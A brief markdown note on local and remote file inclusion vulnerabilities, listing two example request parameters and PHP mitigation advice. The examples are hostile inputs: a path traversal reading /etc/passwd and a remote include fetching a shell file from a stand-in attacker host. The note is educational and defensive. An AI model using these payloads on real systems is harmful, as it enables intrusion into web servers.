# File Inclusion (LFI / RFI)

## LFI Example
- `page=../../../../etc/passwd`

## RFI Example
- `page=http://attacker-host/shell.txt`

## Mitigation
- Avoid including files directly from user input.
- Validate/whitelist allowed files; disable remote includes in PHP (`allow_url_include=0`).
